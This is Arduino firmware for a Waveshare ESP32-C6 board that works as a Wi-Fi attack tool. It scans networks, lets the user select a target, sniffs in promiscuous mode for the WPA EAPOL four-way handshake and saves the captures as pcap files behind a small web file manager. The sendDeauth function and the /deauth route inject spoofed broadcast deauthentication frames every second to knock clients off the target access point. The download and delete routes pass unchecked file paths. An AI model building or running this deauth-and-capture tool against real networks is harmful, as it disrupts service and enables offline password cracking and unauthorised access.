#include <Arduino_GFX_Library.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include <SD.h>
#include <LittleFS.h>
#include <SPI.h>
#include <WebServer.h>
#include <WebSocketsServer.h>
#include "web_interface.h"

// --- HARDWARE CONFIGURATION (Waveshare ESP32-C6-LCD-1.47) ---
#define TFT_MOSI 6
#define TFT_SCLK 7
#define TFT_CS 14
#define TFT_DC 15
#define TFT_RST 23
#define TFT_BL 22
#define BUTTON_PIN 9

// --- SD CARD PINS ---
#define SD_SCLK 18
#define SD_MISO 19
#define SD_MOSI 20
#define SD_CS 5

// --- DISPLAY SETTINGS ---
#define SCREEN_W 320
#define SCREEN_H 172
#define HEADER_H 24
#define FOOTER_H 20

// --- COLORS (RGB565) ---
#define C_BLACK   0x0000
#define C_WHITE   0xFFFF
#define C_GREEN   0x07E0
#define C_RED     0xF800
#define C_CYAN    0x07FF
#define C_YELLOW  0xFFE0
#define C_ORANGE  0xFD20
#define C_GREY    0x4208
#define C_LGREY   0xBDF7
#define C_MAGENTA 0xF81F
#define C_DARK_BG 0x10A2

// --- OBJECTS ---
Arduino_DataBus *bus = new Arduino_ESP32SPI(TFT_DC, TFT_CS, TFT_SCLK, TFT_MOSI, -1);
Arduino_GFX *gfx = new Arduino_ST7789(bus, TFT_RST, 1, true, 172, 320, 34, 0, 34, 0);
WebServer server(80);
WebSocketsServer ws(81);

// --- STORAGE ---
fs::FS *activeFS = &SD;
bool usingSD = false;
String storageName = "NONE";

// --- PCAP CONFIG ---
#define PCAP_MAGIC 0xa1b2c3d4
#define LINKTYPE_80211 105
struct __attribute__((packed)) pcap_global_header {
  uint32_t magic_number;
  uint16_t version_major;
  uint16_t version_minor;
  int32_t thiszone;
  uint32_t sigfigs;
  uint32_t snaplen;
  uint32_t network;
};

struct __attribute__((packed)) pcap_packet_header {
  uint32_t ts_sec;
  uint32_t ts_usec;
  uint32_t incl_len;
  uint32_t orig_len;
};

// --- RING BUFFER FOR PACKET CAPTURE ---
// ESP32-C6 has ~512KB SRAM. We can afford a decent buffer.
#define RX_BUF_SIZE 32768
uint8_t *rxBuffer = nullptr;
volatile uint32_t rxHead = 0;
volatile uint32_t rxTail = 0;
volatile bool bufferOverflow = false;
volatile uint32_t droppedPackets = 0;

File pcapFile;
String pcapFileName = "";
String targetSSID = "";
int targetChannel = 1;
uint8_t targetBSSID[6] = {0,0,0,0,0,0};
bool hasTargetBSSID = false;

// --- STATE VARIABLES ---
volatile uint32_t packetCount = 0;
volatile uint32_t eapolCount = 0;
volatile uint32_t totalSize = 0;
bool handshake[4] = {false, false, false, false};

#define MAX_LOG_LINES 6
String terminalLogs[MAX_LOG_LINES];
bool newLogAvailable = false;

enum State {
  WIFI_SCAN,
  WIFI_SELECT,
  SNIFFING,
  WEB_SERVER,
  WEB_MONITOR
};
State currentState = WIFI_SCAN;
bool needsRedraw = true;
bool screenEnabled = true;

// --- BUTTON DEBOUNCE ---
int buttonState = HIGH;
int lastButtonState = HIGH;
unsigned long lastDebounceTime = 0;
int clickCount = 0;
unsigned long lastClickTime = 0;

int networkCount = 0;
int selectedIndex = 0;
uint32_t lastUpdateMillis = 0;
uint32_t lastDrawPacketCount = 0;
uint32_t lastWsUpdateMillis = 0;

// --- DEAUTH CONFIG ---
unsigned long lastDeauthTime = 0;
const int DEAUTH_INTERVAL = 1000; // Send deauth every 1 second if enabled
bool deauthEnabled = false;

// --- FUNCTION PROTOTYPES ---
void handleButton();
void onSingleClick();
void onDoubleClick();
void scanNetworks();
void startSniffing();
void stopSniffingAndStartWeb();
void startWebMonitor();
void drawWiFiList();
void updateSnifferScreen();
void processBufferAndWrite();
void sendDeauth();
void addLog(String msg);
String formatBytes(uint32_t bytes);
void setupWebRoutes();
void broadcastStatus();

// --- INTERRUPT HANDLER (ZERO COPY TO RING BUFFER) ---
void IRAM_ATTR wifi_promiscuous_rx(void* buf, wifi_promiscuous_pkt_type_t type) {
    if (currentState != SNIFFING && currentState != WEB_MONITOR) return;

    wifi_promiscuous_pkt_t* pkt = (wifi_promiscuous_pkt_t*)buf;
    uint8_t* payload = pkt->payload;
    uint32_t len = pkt->rx_ctrl.sig_len;

    if (len < 24) return;

    uint8_t frame_ctrl = payload[0];
    uint8_t type_code = (frame_ctrl >> 2) & 0x03;
    uint8_t subtype = (frame_ctrl >> 4) & 0xF;

    // Filter: Only Data frames (Type 2) are needed for EAPOL
    // Also Beacons (Type 0, Subtype 8) if we want to track AP presence, but let's stick to Data to save buffer
    if (type_code != 2) return;

    // --- EAPOL DETECTION LOGIC ---
    int header_len = 24;
    bool is_qos = (subtype & 0x8) == 0x8; // Data subtypes 8-15 are QoS
    if (is_qos) header_len += 2;

    bool isEAPOL = false;

    // Check for LLC/SNAP (AA AA 03 00 00 00) and EtherType (88 8E)
    // Payload[header_len] starts the LLC
    if (len >= header_len + 8) {
        if (payload[header_len] == 0xAA && payload[header_len+1] == 0xAA &&
            payload[header_len+6] == 0x88 && payload[header_len+7] == 0x8E) {

            isEAPOL = true;
            // EAPOL Frame found.
            // Structure: [MAC Hdr] [LLC/SNAP] [EtherType] [EAPOL Hdr(4)] [Body]
            // EAPOL Hdr: Version(1) Type(1) Length(2)
            // Body: Descriptor Type(1) Key Information(2) ...

            // Offset to Key Information: Header + 8 (LLC) + 4 (EAPOL) + 1 (Desc Type)
            int key_info_idx = header_len + 8 + 4 + 1;

            if (len >= key_info_idx + 2) {
                uint16_t key_info = (payload[key_info_idx] << 8) | payload[key_info_idx+1];

                // Bitmasks (Big Endian logic applied to byte array above)
                // Key Info is 2 bytes.
                // B0-B2: Key Descriptor Version
                // B3: Key Type (Group/Pairwise)
                // B4-B5: Key Index
                // B6: Install
                // B7: Key ACK
                // B8: Key MIC
                // B9: Secure
                // B10: Error
                // B11: Request
                // B12: Encrypted
                // B13: SMK Message

                // M1: KeyACK=1, KeyMIC=0, Install=0, Secure=0, Error=0, Request=0, Encrypted=0
                // M2: KeyACK=0, KeyMIC=1, Install=0, Secure=0, Error=0, Request=0, Encrypted=0
                // M3: KeyACK=1, KeyMIC=1, Install=1, Secure=1, Error=0, Request=0, Encrypted=1
                // M4: KeyACK=0, KeyMIC=1, Install=0, Secure=1, Error=0, Request=0, Encrypted=0

                bool key_ack = (key_info & 0x0080);
                bool key_mic = (key_info & 0x0100);
                bool install = (key_info & 0x0040);
                // bool secure  = (key_info & 0x0200); // Wait, endian check:
                // payload[idx] is MSB. payload[idx+1] is LSB.
                // 0x0080 is bit 7 of MSB. Correct.
                // 0x0100 is bit 0 of MSB? No.
                // Wait. uint16_t key_info = (MSB << 8) | LSB.
                // Bits are 0..15.
                // IEEE 802.11 defines bits:
                // B0-2: Version
                // B3: Type (0=Group, 1=Pairwise)
                // B4-5: Index
                // B6: Install
                // B7: Key Ack
                // B8: Key MIC
                // B9: Secure
                // B10: Error
                // B11: Request
                // B12: Encrypted

                // So:
                // Install = (key_info & (1<<6))
                // Ack     = (key_info & (1<<7))
                // MIC     = (key_info & (1<<8))
                // Secure  = (key_info & (1<<9))

                bool b_install = (key_info & (1<<6));
                bool b_ack     = (key_info & (1<<7));
                bool b_mic     = (key_info & (1<<8));
                bool b_secure  = (key_info & (1<<9));

                // Detection Logic
                if (b_ack && !b_mic) { handshake[0] = true; } // M1
                else if (!b_ack && b_mic && !b_secure) { handshake[1] = true; } // M2
                else if (b_ack && b_mic && b_install) { handshake[2] = true; } // M3
                else if (!b_ack && b_mic && b_secure && !b_install) { handshake[3] = true; } // M4
            }
        }
    }

    if (isEAPOL) eapolCount++;

    uint32_t nextHead = (rxHead + len + 4) % RX_BUF_SIZE;
    if (nextHead == rxTail) {
        droppedPackets++;
        bufferOverflow = true;
        return;
    }

    // Write Length (2 bytes) + Payload
    rxBuffer[rxHead] = (len >> 8) & 0xFF;
    rxBuffer[(rxHead + 1) % RX_BUF_SIZE] = len & 0xFF;

    // Hand-rolled memcpy for ring buffer
    uint32_t idx = (rxHead + 2) % RX_BUF_SIZE;
    uint32_t first_chunk = len;
    uint32_t second_chunk = 0;

    if (idx + len > RX_BUF_SIZE) {
        first_chunk = RX_BUF_SIZE - idx;
        second_chunk = len - first_chunk;
    }

    memcpy(&rxBuffer[idx], payload, first_chunk);
    if (second_chunk > 0) {
        memcpy(&rxBuffer[0], payload + first_chunk, second_chunk);
    }

    rxHead = (idx + len) % RX_BUF_SIZE; // Update Head

    packetCount++;
    totalSize += len;
}

// --- SETUP ---
void setup() {
    Serial.begin(115200);

    // Pin Init
    pinMode(BUTTON_PIN, INPUT_PULLUP);
    pinMode(TFT_BL, OUTPUT);
    digitalWrite(TFT_BL, HIGH);

    // Display Init
    gfx->begin();
    gfx->fillScreen(C_BLACK);
    gfx->setRotation(1);

    // Banner
    gfx->setTextColor(C_CYAN);
    gfx->setTextSize(2);
    gfx->setCursor(60, 60);
    gfx->print("SYSTEM BOOT");
    gfx->setTextSize(1);
    gfx->setCursor(60, 90);
    gfx->print("WAVESHARE C6");

    // Allocate Ring Buffer
    rxBuffer = (uint8_t*)malloc(RX_BUF_SIZE);
    if (!rxBuffer) {
        gfx->setTextColor(C_RED);
        gfx->setCursor(10, 110);
        gfx->print("RAM ALLOC FAILED!");
        while(1);
    }

    delay(1000);

    // Storage Init
    gfx->fillScreen(C_BLACK);
    gfx->setCursor(10, 20);
    gfx->setTextColor(C_WHITE);
    gfx->println("Mounting Storage...");

    SPIClass* sd_spi = new SPIClass(FSPI);
    sd_spi->begin(SD_SCLK, SD_MISO, SD_MOSI, SD_CS);
    pinMode(SD_CS, OUTPUT);
    digitalWrite(SD_CS, HIGH);

    if (SD.begin(SD_CS, *sd_spi, 80000000)) { // High speed SD
        activeFS = &SD;
        usingSD = true;
        storageName = "SD CARD";
        gfx->println("SD Mount: OK");
    } else {
        gfx->println("SD Mount: FAIL");
        gfx->println("Trying Internal (LittleFS)...");
        if (LittleFS.begin(true)) {
            activeFS = &LittleFS;
            usingSD = false;
            storageName = "INTERNAL";
            gfx->println("LittleFS: OK");
        } else {
            storageName = "NO STORAGE";
            gfx->setTextColor(C_RED);
            gfx->println("CRITICAL: NO STORAGE");
        }
    }

    delay(1000);
    scanNetworks();
}

// --- LOOP ---
void loop() {
    handleButton();

    if (currentState == WEB_SERVER || currentState == WEB_MONITOR) {
        server.handleClient();
        ws.loop();

        if (currentState == WEB_MONITOR && (millis() - lastWsUpdateMillis > 500)) {
            broadcastStatus();
            lastWsUpdateMillis = millis();
        }
    }

    if (currentState == SNIFFING || currentState == WEB_MONITOR) {
        processBufferAndWrite();

        // Deauth injection
        if (deauthEnabled && hasTargetBSSID && (millis() - lastDeauthTime > DEAUTH_INTERVAL)) {
            sendDeauth();
            lastDeauthTime = millis();
        }

        // Only update screen if enabled
        if (screenEnabled && (millis() - lastUpdateMillis > 200)) {
             if (currentState == SNIFFING) updateSnifferScreen();
             // In WEB_MONITOR we might want to keep screen off or show minimal info
             if (currentState == WEB_MONITOR) {
                 // Maybe show just a "MONITORING" text
             }
             lastUpdateMillis = millis();
        }
    }

    if (needsRedraw) {
        if (currentState == WIFI_SELECT) drawWiFiList();
        needsRedraw = false;
    }
}

// --- LOGIC: BUTTON ---
void handleButton() {
    int reading = digitalRead(BUTTON_PIN);
    if (reading != lastButtonState) lastDebounceTime = millis();

    if ((millis() - lastDebounceTime) > 50) {
        if (reading != buttonState) {
            buttonState = reading;
            if (buttonState == LOW) {
                clickCount++;
                lastClickTime = millis();
            }
        }
    }
    lastButtonState = reading;

    if (clickCount > 0 && (millis() - lastClickTime > 300)) {
        if (clickCount == 1) onSingleClick();
        else if (clickCount >= 2) onDoubleClick();
        clickCount = 0;
    }
}

void onSingleClick() {
    if (currentState == WIFI_SELECT) {
        selectedIndex++;
        if (selectedIndex >= networkCount) selectedIndex = 0;
        needsRedraw = true;
    } else if (currentState == SNIFFING) {
        // Toggle Deauth
        deauthEnabled = !deauthEnabled;
        addLog(deauthEnabled ? "DEAUTH: ACTIVE" : "DEAUTH: OFF");
        updateSnifferScreen();
    }
}

void onDoubleClick() {
    if (currentState == WIFI_SELECT && networkCount > 0) {
        // Here we choose mode
        // For now, default to Sniffing (Screen)
        // Ideally we show a menu.
        // Let's cycle: Select -> Sniff (Screen) -> Web Monitor -> Select

        targetSSID = WiFi.SSID(selectedIndex);
        targetChannel = WiFi.channel(selectedIndex);
        uint8_t* bssid = WiFi.BSSID(selectedIndex);
        memcpy(targetBSSID, bssid, 6);
        hasTargetBSSID = true;

        startSniffing();
    } else if (currentState == SNIFFING) {
        // Switch to Web Monitor
        startWebMonitor();
    } else if (currentState == WEB_MONITOR) {
        stopSniffingAndStartWeb();
    } else if (currentState == WEB_SERVER) {
        ESP.restart();
    }
}

// --- LOGIC: FUNCTIONS ---
void scanNetworks() {
    currentState = WIFI_SELECT;
    WiFi.mode(WIFI_STA);
    WiFi.disconnect();

    gfx->fillScreen(C_BLACK);
    gfx->setTextColor(C_CYAN);
    gfx->setCursor(20, 80);
    gfx->setTextSize(2);
    gfx->println("SCANNING...");

    networkCount = WiFi.scanNetworks();
    selectedIndex = 0;
    needsRedraw = true;
}

void startSniffingCommon() {
    packetCount = 0;
    totalSize = 0;
    eapolCount = 0;
    droppedPackets = 0;
    deauthEnabled = false;
    memset(handshake, 0, sizeof(handshake));
    for(int i=0; i<MAX_LOG_LINES; i++) terminalLogs[i] = "";

    // File Init
    String cleanSSID = targetSSID;
    cleanSSID.replace(" ", "_");
    String safeSSID = "";
    for(unsigned int i=0; i<cleanSSID.length(); i++) {
        if(isalnum(cleanSSID[i]) || cleanSSID[i]=='_') safeSSID += cleanSSID[i];
    }
    if(safeSSID.length() > 8) safeSSID = safeSSID.substring(0, 8);
    if(safeSSID.length() == 0) safeSSID = "dump";

    int i = 0;
    do {
        pcapFileName = "/" + safeSSID + "_" + String(i) + ".pcap";
        i++;
    } while (activeFS->exists(pcapFileName));

    pcapFile = activeFS->open(pcapFileName, FILE_WRITE);
    if (pcapFile) {
        pcap_global_header header = {PCAP_MAGIC, 2, 4, 0, 0, 65535, LINKTYPE_80211};
        pcapFile.write((uint8_t*)&header, sizeof(header));
    }

    rxHead = 0;
    rxTail = 0;
}

void startSniffing() {
    startSniffingCommon();
    currentState = SNIFFING;
    screenEnabled = true;

    wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_ALL };
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&wifi_promiscuous_rx);
    esp_wifi_set_channel(targetChannel, WIFI_SECOND_CHAN_NONE);

    gfx->fillScreen(C_BLACK);
    gfx->fillRect(0, 0, SCREEN_W, HEADER_H, C_DARK_BG);
    gfx->drawFastHLine(0, HEADER_H, SCREEN_W, C_CYAN);
    gfx->setTextColor(C_WHITE);
    gfx->setTextSize(1);
    gfx->setCursor(5, 8);
    gfx->print("TGT: "); gfx->print(targetSSID.substring(0, 10));
    gfx->setCursor(180, 8);
    gfx->print("CH:"); gfx->print(targetChannel);

    addLog("SNIFFER STARTED");
    addLog("FILE: " + pcapFileName);
}

void startWebMonitor() {
    // Stop current promiscuous to config AP
    esp_wifi_set_promiscuous(false);

    // Setup SoftAP on Target Channel
    WiFi.mode(WIFI_AP);
    WiFi.softAP("EAPOL_MONITOR", "12345678", targetChannel); // Important: Same channel

    // Re-enable Promiscuous
    // Note: ESP32 might not like Promiscuous + AP on same channel without careful filter
    // But we try.
    wifi_promiscuous_filter_t filter = { .filter_mask = WIFI_PROMIS_FILTER_MASK_ALL };
    esp_wifi_set_promiscuous_filter(&filter);
    esp_wifi_set_promiscuous(true);
    esp_wifi_set_promiscuous_rx_cb(&wifi_promiscuous_rx);
    // Channel is already set by softAP

    currentState = WEB_MONITOR;
    screenEnabled = false; // "Screen Closed Mode"

    gfx->fillScreen(C_BLACK);
    digitalWrite(TFT_BL, LOW); // Turn off backlight

    setupWebRoutes();
    addLog("WEB MONITOR STARTED");
}

void stopSniffingAndStartWeb() {
    esp_wifi_set_promiscuous(false);

    // FLUSH BUFFER BEFORE CLOSING
    processBufferAndWrite();
    if (pcapFile) {
        pcapFile.flush();
        pcapFile.close();
    }

    currentState = WEB_SERVER;
    screenEnabled = true;
    digitalWrite(TFT_BL, HIGH);

    WiFi.softAP("EAPOL_MANAGER", "12345678");

    gfx->fillScreen(C_BLACK);
    gfx->setTextColor(C_GREEN);
    gfx->setTextSize(2);
    gfx->setCursor(20, 20);
    gfx->println("WEB MODE ACTIVE");

    gfx->setTextSize(1);
    gfx->setTextColor(C_WHITE);
    gfx->setCursor(20, 60);
    gfx->println("SSID: EAPOL_MANAGER");
    gfx->println("IP:   192.168.4.1");

    setupWebRoutes();
}

void processBufferAndWrite() {
    if (!pcapFile) return;

    while (rxTail != rxHead) {
        uint8_t h = rxBuffer[rxTail];
        uint8_t l = rxBuffer[(rxTail + 1) % RX_BUF_SIZE];
        uint32_t len = (h << 8) | l;

        rxTail = (rxTail + 2) % RX_BUF_SIZE;

        static uint8_t pktBuf[2500];
        if (len > 2500) len = 2500;

        for (uint32_t i = 0; i < len; i++) {
            pktBuf[i] = rxBuffer[rxTail];
            rxTail = (rxTail + 1) % RX_BUF_SIZE;
        }

        pcap_packet_header hdr;
        unsigned long now = micros();
        hdr.ts_sec = now / 1000000;
        hdr.ts_usec = now % 1000000;
        hdr.incl_len = len;
        hdr.orig_len = len;

        pcapFile.write((uint8_t*)&hdr, sizeof(hdr));
        pcapFile.write(pktBuf, len);
    }
}

void sendDeauth() {
    uint8_t packet[26];
    packet[0] = 0xC0; packet[1] = 0x00;
    packet[2] = 0x3A; packet[3] = 0x01;
    memset(&packet[4], 0xFF, 6);
    memcpy(&packet[10], targetBSSID, 6);
    memcpy(&packet[16], targetBSSID, 6);
    packet[22] = 0x00; packet[23] = 0x00;
    packet[24] = 0x07; packet[25] = 0x00;

    esp_wifi_80211_tx(WIFI_IF_STA, packet, sizeof(packet), true);
    addLog(">> DEAUTH SENT");
}

void setupWebRoutes() {
    server.on("/", []() {
        if(currentState == WEB_MONITOR) {
             String html = FPSTR(index_html);
             // Inject a small script to auto-switch tab to monitor
             html.replace("<body>", "<body onload=\"show('monitor')\">");
             server.send(200, "text/html", html);
             return;
        }

        // Normal File Manager
        String html = FPSTR(index_html);
        String fileList = "";

        File root = activeFS->open("/");
        File file = root.openNextFile();
        while(file){
            if(!file.isDirectory()){
                String fname = file.name();
                if (fname.endsWith(".pcap")) {
                    fileList += "<tr><td>" + fname + "</td><td>" + formatBytes(file.size()) + "</td><td><a href='/download?file=" + fname + "' class='btn btn-dl' style='width:auto;display:inline-block'>DL</a> <a href='/delete?file=" + fname + "' class='btn btn-dan' style='width:auto;display:inline-block'>DEL</a></td></tr>";
                }
            }
            file = root.openNextFile();
        }
        html.replace("<!-- INJECT -->", fileList);

        String stInfo = storageName;
        if (usingSD) stInfo += " | " + String(SD.usedBytes() / (1024*1024)) + " / " + String(SD.totalBytes() / (1024*1024)) + " MB";
        else stInfo += " | " + String(LittleFS.usedBytes() / (1024*1024)) + " / " + String(LittleFS.totalBytes() / (1024*1024)) + " MB";

        html.replace("Loading...", stInfo);
        server.send(200, "text/html", html);
    });

    server.on("/deauth", [](){
       deauthEnabled = !deauthEnabled;
       addLog(deauthEnabled ? "WEB: DEAUTH ON" : "WEB: DEAUTH OFF");
       server.send(200, "text/plain", "OK");
    });

    server.on("/stop", [](){
       // Stop monitor mode and go to file manager
       stopSniffingAndStartWeb(); // This will close file and flush buffer
       server.send(200, "text/plain", "OK");
    });

    server.on("/download", []() {
        if(server.hasArg("file")) {
            String f = "/" + server.arg("file");
            if(activeFS->exists(f)) {
                File d = activeFS->open(f, "r");
                server.streamFile(d, "application/octet-stream");
                d.close();
            } else server.send(404, "text/plain", "404");
        }
    });

    server.on("/delete", []() {
        if(server.hasArg("file")) {
            String f = "/" + server.arg("file");
            if(activeFS->exists(f)) { activeFS->remove(f); server.send(200, "text/plain", "OK"); }
            else server.send(404, "text/plain", "Fail");
        }
    });

    server.begin();
    ws.begin();
}

void broadcastStatus() {
    String json = "{\"pkts\":" + String(packetCount) + ",\"size\":\"" + formatBytes(totalSize) + "\",\"eapol\":" + String(eapolCount) + ",\"deauth\":" + (deauthEnabled?"true":"false");

    json += ",\"hs\":[";
    for(int i=0; i<4; i++) {
        json += handshake[i] ? "true" : "false";
        if(i<3) json += ",";
    }
    json += "]}";

    ws.broadcastTXT(json);
}

void updateSnifferScreen() {
    // Optimized partial redraw
    gfx->fillRect(20, 40, 100, 30, C_BLACK);
    gfx->setTextSize(3);
    gfx->setTextColor(C_WHITE);
    gfx->setCursor(20, 40);
    gfx->print(packetCount);

    gfx->fillRect(140, 50, 150, 15, C_BLACK);
    gfx->setTextSize(1);
    gfx->setTextColor(C_CYAN);
    gfx->setCursor(140, 50);
    gfx->print("SIZE: "); gfx->print(formatBytes(totalSize));

    gfx->fillRect(20, 90, 200, 15, C_BLACK);
    gfx->setCursor(20, 90);
    gfx->setTextColor(C_YELLOW);
    gfx->print("EAPOL: "); gfx->print(eapolCount);

    gfx->setCursor(140, 90);
    gfx->setTextColor(deauthEnabled ? C_RED : C_GREY);
    gfx->print(deauthEnabled ? "DEAUTH: ON" : "DEAUTH: OFF");

    // Indicators
    int bx = 20, by = 110, bw = 30, bh = 20, gap = 5;
    for(int i=0; i<4; i++) {
        uint16_t color = handshake[i] ? C_GREEN : C_GREY;
        // Only draw if changed? Hard to track previous state here without static array
        // Just draw is fine, small rectangles
        gfx->fillRect(bx + (i*(bw+gap)), by, bw, bh, color);
        gfx->drawRect(bx + (i*(bw+gap)), by, bw, bh, C_WHITE);
        gfx->setTextColor(C_BLACK);
        gfx->setCursor(bx + (i*(bw+gap)) + 10, by + 5);
        gfx->print(i+1);
    }

    if (newLogAvailable) {
        int logY = SCREEN_H - FOOTER_H - (MAX_LOG_LINES * 10) - 5;
        for(int i=0; i<MAX_LOG_LINES; i++) {
            gfx->fillRect(180, logY + (i*10), 140, 8, C_BLACK);
            gfx->setCursor(180, logY + (i*10));
            gfx->setTextColor(C_LGREY);
            if (terminalLogs[i].indexOf("EAPOL") >= 0) gfx->setTextColor(C_GREEN);
            if (terminalLogs[i].indexOf("DEAUTH") >= 0) gfx->setTextColor(C_RED);
            gfx->print(terminalLogs[i]);
        }
        newLogAvailable = false;
    }
}

void drawWiFiList() {
    gfx->fillScreen(C_BLACK);
    gfx->fillRect(0, 0, SCREEN_W, HEADER_H, C_DARK_BG);
    gfx->drawFastHLine(0, HEADER_H, SCREEN_W, C_MAGENTA);
    gfx->setTextColor(C_WHITE);
    gfx->setTextSize(1);
    gfx->setCursor(5, 8);
    gfx->print("SELECT TARGET");

    if (networkCount == 0) {
        gfx->setCursor(20, 60);
        gfx->setTextColor(C_RED);
        gfx->println("NO NETWORKS");
        return;
    }

    int cardY = 40;
    int cardH = 80;
    int cardW = SCREEN_W - 40;
    int cardX = 20;

    gfx->drawRect(cardX, cardY, cardW, cardH, C_CYAN);
    gfx->fillRect(cardX+1, cardY+1, cardW-2, cardH-2, 0x18E3);

    gfx->setCursor(cardX + 10, cardY + 15);
    gfx->setTextColor(C_YELLOW);
    gfx->setTextSize(2);
    String ssid = WiFi.SSID(selectedIndex);
    if(ssid.length() > 14) gfx->setTextSize(1);
    gfx->println(ssid);

    gfx->setTextSize(1);
    gfx->setCursor(cardX + 10, cardY + 45);
    gfx->setTextColor(C_LGREY);
    gfx->print("CH: "); gfx->print(WiFi.channel(selectedIndex));
    gfx->print("  RSSI: "); gfx->print(WiFi.RSSI(selectedIndex));

    gfx->setCursor(cardX + 10, cardY + 60);
    wifi_auth_mode_t enc = WiFi.encryptionType(selectedIndex);
    String encStr = "OPEN";
    if (enc == WIFI_AUTH_WEP) encStr = "WEP";
    else if (enc == WIFI_AUTH_WPA_PSK) encStr = "WPA";
    else if (enc == WIFI_AUTH_WPA2_PSK) encStr = "WPA2";
    else if (enc == WIFI_AUTH_WPA_WPA2_PSK) encStr = "WPA/WPA2";
    else if (enc == WIFI_AUTH_WPA3_PSK) encStr = "WPA3";
    gfx->print("SEC: "); gfx->print(encStr);

    gfx->drawFastHLine(0, SCREEN_H - FOOTER_H, SCREEN_W, C_MAGENTA);
    gfx->setCursor(5, SCREEN_H - 14);
    gfx->setTextColor(C_WHITE);
    gfx->print("BTN: NEXT | DBL: START");
}
